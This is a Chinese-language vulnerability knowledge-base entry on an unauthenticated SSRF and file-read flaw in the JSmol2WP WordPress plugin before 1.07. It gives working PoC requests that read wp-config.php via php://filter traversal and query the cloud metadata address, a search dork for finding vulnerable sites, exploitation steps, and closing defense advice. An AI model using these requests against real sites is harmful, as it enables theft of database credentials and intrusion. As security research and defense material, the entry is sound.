---
id: web-generic-ssrf-jsmol2wp-wordpress-plugin-query-ssrf-wp-config
title: JSmol2WP WordPress 插件 < 1.07 未授权 SSRF：jsmol.php 的 query 参数经 getRawDataFromDatabase 拉取任意资源，php://filter 直读 wp-config.php
type: scenario
domain: web
path: web/generic/ssrf
technique: jsmol2wp-wordpress-plugin-query-ssrf
tags:
- wordpress
- plugin
- ssrf
- unauthenticated
- php-filter
- file-read
- wp-config
- jsmol2wp
- dork
cve: []
affected_versions: JSmol2WP < 1.07
severity: high
confidence: medium
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1367
  verified_at: '2026-12-18T15:57:56+08:00'
  notes: 已对照原文核对：jsmol.php 的 isform=true&call=getRawDataFromDatabase&query=php://filter/resource=../../../../wp-config.php、版本<1.07 未授权 SSRF、dork inurl:wp-content/plugins/jsmol2wp 及 257 条结果（图 04）与原文一致。
url: /docs/web/generic/ssrf/web-generic-ssrf-jsmol2wp-wordpress-plugin-query-ssrf-wp-config/
draft: false
kb_aliases:
- JSmol2WP SSRF
- JSmol2WP 未授权 SSRF
- WordPress JSmol2WP 任意文件读取
- jsmol.php getRawDataFromDatabase
- WordPress 插件 SSRF php filter
- wp-config.php 读取 SSRF
---

## 一句话结论

WordPress 插件 JSmol2WP 1.07 之前的版本中，未认证可访问的 `wp-content/plugins/jsmol2wp/php/jsmol.php`（`isform=true&call=getRawDataFromDatabase` 分支）会把 `query` 参数当作数据源去读取并返回：`query=http(s)://...` 即服务端 SSRF，`query=php://filter/resource=../../../../wp-config.php` 可直接读出 wp-config.php（数据库账号口令等）。

## 原理

- `jsmol.php` 是 JSmol2WP 提供给前端 JSmol 取数据的入口；`call=getRawDataFromDatabase` 分支直接用 `query` 去获取数据（file_get_contents 一类封装器调用），没有做协议/路径/来源校验。
- PHP 的 stream wrapper 机制使 `query` 能表达多种来源：`http(s)://` 触发服务端 HTTP 请求（SSRF，可回显响应）；`php://filter/resource=<path>` 以过滤器包装器读取本地文件；配合 `../../../../` 穿越到 WordPress 根目录的 `wp-config.php`。
- 为什么未授权：该 PHP 文件位于 `wp-content/plugins` 下，WordPress 会直接执行插件目录中的独立 PHP 文件，不经过 WP 登录校验，因此无需登录。
- 拿到 wp-config.php 可获得 DB_NAME/DB_USER/DB_PASSWORD/DB_HOST 和认证 salts，进一步可连数据库（若可访问）或伪造登录 Cookie。
- `isform=true` 为进入该分支的开关参数（配合 `call=getRawDataFromDatabase`）。

## 触发条件

- 目标 WordPress 装了 JSmol2WP 插件，版本 < 1.07。
- `wp-content/plugins/jsmol2wp/php/jsmol.php` 可直接访问（无 .htaccess/WAF 拦截）。
- SSRF：服务器能出网 / 能访问内网目标；文件读：PHP 进程对 wp-config.php 有读权限（默认有）。
- 用 `inurl:wp-content/plugins/jsmol2wp` 等 dork 可在公网搜索引擎批量发现（文中示例命中 257 条）。

## 利用步骤

1. 发现：搜索引擎 dork `inurl:wp-content/plugins/jsmol2wp`，或路径枚举 `/wp-content/plugins/jsmol2wp/`。
2. 确认插件存在且版本 < 1.07（看 readme.txt / 静态文件）。
3. 读 wp-config：`GET /wp-content/plugins/jsmol2wp/php/jsmol.php?isform=true&call=getRawDataFromDatabase&query=php://filter/resource=../../../../wp-config.php`，响应中出现 DB 配置。
4. SSRF：`query=https://<canary>/` 或内网地址，确认服务端回连/回显。
5. 用拿到的 DB 凭据尝试直连数据库，或继续读取其他文件（.htaccess、插件配置等）。

## PoC

```
GET /wp-content/plugins/jsmol2wp/php/jsmol.php?isform=true&call=getRawDataFromDatabase&query=php://filter/resource=../../../../wp-config.php HTTP/1.1
Host: <target>

GET /wp-content/plugins/jsmol2wp/php/jsmol.php?isform=true&call=getRawDataFromDatabase&query=http://169.254.169.254/latest/meta-data/ HTTP/1.1
Host: <target>
```

Dork：`inurl:wp-content/plugins/jsmol2wp`

## 变体与关联

- 变体：`query` 换成 `http(s)://` 任意内网地址做 SSRF/端口探测；换成 `file:///etc/passwd` 或 `php://filter/convert.base64-encode/resource=...` 读文件（后者可规避响应中特殊字符问题）。
- 关联：同类「WordPress 插件 PHP 文件直接用封装器读 URL」的 SSRF 还有 Qards 插件的 `html2canvasproxy.php`（见 [[web-generic-ssrf-qards-wordpress-html2canvasproxy-url]]）。
- 边界：插件 ≥ 1.07、jsmol.php 被 WAF 拦截、`allow_url_fopen` 关闭（http wrapper 失效，但 php://filter 仍可用）、`open_basedir` 限制目录穿越。

## 检测与防御

- 升级/删除 JSmol2WP 插件；禁止直接访问插件目录中的独立 PHP 入口。
- WAF 拦截 query 参数中的 `php://`、`http://`；限制插件目录 PHP 直接访问。
- 在 php.ini 设置 `open_basedir`、关闭 `allow_url_fopen`/`allow_url_include`，降低封装器危害。
- 检测：jsmol.php 请求中 query 含 `php://`、`../`、外网 URL；异常访问 wp-config.php 的请求。
